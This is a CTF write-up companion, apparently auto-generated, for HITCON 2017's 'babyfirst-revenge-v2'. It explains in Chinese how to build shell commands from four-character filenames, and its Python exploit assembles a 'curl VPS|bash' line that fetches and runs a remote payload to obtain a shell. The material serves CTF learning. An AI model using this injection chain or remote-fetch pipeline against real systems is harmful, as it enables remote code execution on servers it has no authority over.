# baby-first-revenge-v2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BBD8B5EB3E22FCA7`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: RCE/hitcon-2017-babyfirst-revenge-v2/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/RCE/hitcon-2017-babyfirst-revenge-v2/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

这里就有另一个思路，因为 ls 的按字典顺序排序，由于符号(- >)在字母之前，才导致需要 >> 附加到文件尾部才能生成正确的 ls -t>g 命令，那么我们尝试将分段的文件名 ls -t >g 逆向生成，使得字母在前面，比如g> t- sl，之后再利用 rev 命令反转过来，得到正确的 ls -t>g 命令。 又由于 t 在 s 的后面，直接这样生成会导致排序出错，实际生成这样的命令 g> sl t-，因此可以加入 h 参数，h 是用作格式化 l 参数之后的存储量大小，不带 l 参数则无意义，这里的作用就是使得 ht- 能在 sl 之前，顺利生成 g> -th sl 命令。

## Concept

这里就有另一个思路，因为 ls 的按字典顺序排序，由于符号(- >)在字母之前，才导致需要 >> 附加到文件尾部才能生成正确的 ls -t>g 命令，那么我们尝试将分段的文件名 ls -t >g 逆向生成，使得字母在前面，比如g> t- sl，之后再利用 rev 命令反转过来，得到正确的 ls -t>g 命令。 又由于 t 在 s 的后面，直接这样生成会导致排序出错，实际生成这样的命令 g> sl t-，因此可以加入 h 参数，h 是用作格式化 l 参数之后的存储量大小，不带 l 参数则无意义，这里的作用就是使得 ht- 能在 sl 之前，顺利生成 g> -th sl 命令。

## Objective

Reproduce the documented solution for baby-first-revenge-v2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 的作用

## Tools

curl, python, file

## Phases

### analysis: * 的作用

相当于 $(ls *)，所以如果列出的第一个文件名为命令的话就会返回执行的结果，之后的作为参数传入。 我们先引入 dir 命令，该命令在大多数系统中都是 ls 的 alias。 因此，我们可以在当前目录下生成，g> -th sl dir 文件，通过 *>g（实际结果就是 dir>g），这里用 dir 而不是 ls 则是由于字典顺序的问题，这样 dir 在 * 命令执行后才是第一个被执行的命令，因此就能产生 ls -ht > g 的逆序文件 然后执行 >rev ，*v 会匹配到 rev v，执行后则得到正序的 ls -ht>g。 之后的步骤则跟 babyfirst-revenge 一样了。 exp(by Orange):

```python
import requests
from time import sleep
from urllib import quote

payload = [
    # generate "g> ht- sl" to file "v"
    '>dir',
    '>sl',
    '>g\>',
    '>ht-',
    '*>v',

    # reverse file "v" to file "x", content "ls -th >g"
    '>rev',
    '*v>x',

    # generate `curl VPS|bash`
    # * 为隐去的 VPS ip 地址十进制的某位
    '>\;\\',
    '>sh\\',
    '>ba\\',
    '>\|\\',
    '>2\\',
    '>1*\\',
    '>8*\\',
    '>5*\\',
    '>7*\\',
    '>\ \\',
    '>rl\\',
    '>cu\\',

    # got shell
    'sh x',
    'sh g',
]

r = requests.get('http://127.0.0.1:8009/?reset=1')
for i in payload:
    assert len(i) <= 4
    r = requests.get('http://127.0.0.1:8009/?cmd=' + quote(i))
    print(i)
    sleep(0.1)
```

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `RCE/hitcon-2017-babyfirst-revenge-v2/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/RCE/hitcon-2017-babyfirst-revenge-v2/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
